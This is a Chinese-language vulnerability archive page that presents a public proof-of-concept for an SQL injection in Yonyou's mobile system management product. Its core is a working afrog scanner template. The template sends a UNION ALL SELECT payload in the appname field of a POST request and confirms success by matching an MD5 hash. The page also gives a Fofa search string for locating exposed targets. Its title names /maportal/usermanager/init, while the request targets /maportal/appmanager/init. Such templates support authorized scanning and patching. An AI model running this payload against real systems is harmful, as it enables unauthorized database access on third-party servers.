---
title: 'yonyou-usermanager-init-sqli: 用友移动系统管理 /maportal/usermanager/init 存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友移动系统管理
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-usermanager-init-sqli.yaml
biupoc_url: https://poc.biu.life/ti/IBEIPO4B-obrlj31q3YKZgQP5sVi0fWUNT1EjJLHNpNVyG-R6T3emfhXg8E9bXFbZlvoxpoqt_cSwF5GkV_jnjv1yH-g5KuMxqrpvBrcJUK0u7WGP4qYSu1dQC4X1VM1G0rHe06qyRMkW-csJVYdoA1F3OE1V4EQ
references:
- https://blog.csdn.net/qq_33608000/article/details/127156674
- https://cn-sec.com/archives/2087949.html
- https://github.com/luck-ying/Library-POC/blob/master/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%E7%A7%BB%E5%8A%A8%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86_maportal_appmanager_init_appname_sql%E6%B3%A8%E5%85%A5.py
- https://blog.csdn.net/weixin_58134620/article/details/137688011
- https://github.com/novysodope/fupo_for_yonyou
---

# yonyou-usermanager-init-sqli: 用友移动系统管理 /maportal/usermanager/init 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IBEIPO4B-obrlj31q3YKZgQP5sVi0fWUNT1EjJLHNpNVyG-R6T3emfhXg8E9bXFbZlvoxpoqt_cSwF5GkV_jnjv1yH-g5KuMxqrpvBrcJUK0u7WGP4qYSu1dQC4X1VM1G0rHe06qyRMkW-csJVYdoA1F3OE1V4EQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友移动系统管理
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: "移动系统管理"

## PoC

```yaml
id: yonyou-usermanager-init-sqli

info:
  name: 用友移动系统管理 /maportal/usermanager/init 存在SQL注入漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    Fofa: "移动系统管理"
  reference:
    - https://mp.weixin.qq.com/s/9yZ6kYfku-fXFwtwAc5Alg
  tags: yonyou,sqli
  created: 2024/01/07

set:
  randstr: randomLowercase(5)
rules:
  r0:
    request:
      method: POST
      path: /maportal/appmanager/init
      body: appname=qaxnb' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,sys.fn_varbintohexstr(hashbytes('md5','test')),NULL,NULL,NULL,NULL,NULL,NULL--&sys_type=&loginmode=
    expression: response.status == 200 && response.body.bcontains(b'c8059e2ec7419f590e79d7f1b774bfe6')
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-usermanager-init-sqli-用友移动系统管理-maportal-usermanager-init-存在sql注入漏洞.yaml`](../../pocs/2025/2025_yonyou-usermanager-init-sqli-用友移动系统管理-maportal-usermanager-init-存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-usermanager-init-sqli.yaml
- https://blog.csdn.net/qq_33608000/article/details/127156674
- https://cn-sec.com/archives/2087949.html
- https://github.com/luck-ying/Library-POC/blob/master/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%E7%A7%BB%E5%8A%A8%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86_maportal_appmanager_init_appname_sql%E6%B3%A8%E5%85%A5.py
- https://blog.csdn.net/weixin_58134620/article/details/137688011
- https://github.com/novysodope/fupo_for_yonyou
